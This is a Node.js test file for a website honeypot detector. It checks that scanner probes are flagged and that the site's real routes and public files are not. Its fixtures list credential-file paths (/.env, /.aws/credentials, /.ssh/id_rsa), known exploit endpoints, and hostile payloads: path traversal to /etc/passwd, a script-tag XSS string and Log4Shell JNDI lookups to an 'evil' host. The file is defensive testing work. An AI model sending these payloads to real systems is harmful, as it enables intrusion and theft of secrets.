// Bay may quet (lib/honeypot): bat dung request do lo hong, KHONG BAO GIO trung route / file that cua web.
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { isProbe } from "../lib/honeypot.ts";

const PROBES = [
  "/.env", "/.env.local", "/api/.env", "/.git/config", "/.git/HEAD", "/.aws/credentials", "/.ssh/id_rsa", "/.DS_Store", "/.vscode/sftp.json",
  "/wp-admin/", "/wp-login.php", "/blog/wp-includes/wlwmanifest.xml", "/xmlrpc.php", "/phpmyadmin/index.php", "/pma/", "/cgi-bin/luci",
  "/actuator/env", "/server-status", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/index.php", "/admin.asp", "/login.jsp",
  "/backup.sql", "/db.sqlite", "/site.tar.gz", "/www.zip.bak", "/config.yml", "/docker-compose.yml", "/server.key", "/error.log", "/web.config",
  "/boaform/admin/formLogin", "/HNAP1/", "/_ignition/execute-solution", "/telescope/requests",
];
const RAW = [
  "https://x.test/tools?f=../../etc/passwd", "https://x.test/a/%2e%2e/%2e%2e/etc/passwd", "https://x.test/?q=%3Cscript%3Ealert(1)%3C/script%3E",
  "https://x.test/?x=${jndi:ldap://evil/a}", "https://x.test/?x=%24%7Bjndi:ldap://e/a%7D",
];

test("bat duong dan do lo hong pho bien", () => {
  for (const p of PROBES) assert.equal(isProbe(p, `https://x.test${p}`), true, p);
  for (const u of RAW) assert.equal(isProbe(new URL(u).pathname, u), true, u);
});

test("KHONG chan nham: moi route trong app/, file public/, deep link, .well-known", () => {
  const routes = [];
  const walk = (dir, url) => {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      if (!e.isDirectory()) continue;
      if (e.name.startsWith("_") || e.name.startsWith("@")) continue; // thu muc rieng
      const seg = /^\(.*\)$/.test(e.name) ? "" : /^\[\[?\.{3}/.test(e.name) ? "a/b" : /^\[.*\]$/.test(e.name) ? "vang-sjc-9999" : e.name;
      const next = seg ? `${url}/${seg}` : url;
      routes.push(next);
      walk(path.join(dir, e.name), next);
    }
  };
  walk(path.resolve("app"), "");
  const pub = [];
  const walkPub = (dir, url) => {
    for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
      const u = `${url}/${e.name}`;
      if (e.isDirectory()) walkPub(path.join(dir, e.name), u);
      else pub.push(u);
    }
  };
  walkPub(path.resolve("public"), "");
  assert.ok(routes.length > 40 && pub.length > 5);
  const extra = [
    "/", "/?app=chatai", "/?app=tarot&q=1", "/tai-ve/an-danh-trongdai.zip", "/tai-ve/an-danh-trongdai.apk", "/.well-known/assetlinks.json",
    "/.well-known/security.txt", "/gia-vang/vang-sjc", "/api/movies/12345", "/api/browse?mode=resolve&url=https%3A%2F%2Fvm.tiktok.com%2FZS123%2F",
    "/api/social?q=%40nasa", "/ty-gia?ngay=2026-11-28", "/robots.txt", "/sitemap.xml", "/manifest.webmanifest", "/sw.js", "/icon.svg",
  ];
  for (const p of [...routes, ...pub, ...extra]) {
    const u = `https://diejj.vercel.app${p}`;
    assert.equal(isProbe(new URL(u).pathname, u), false, p);
  }
});
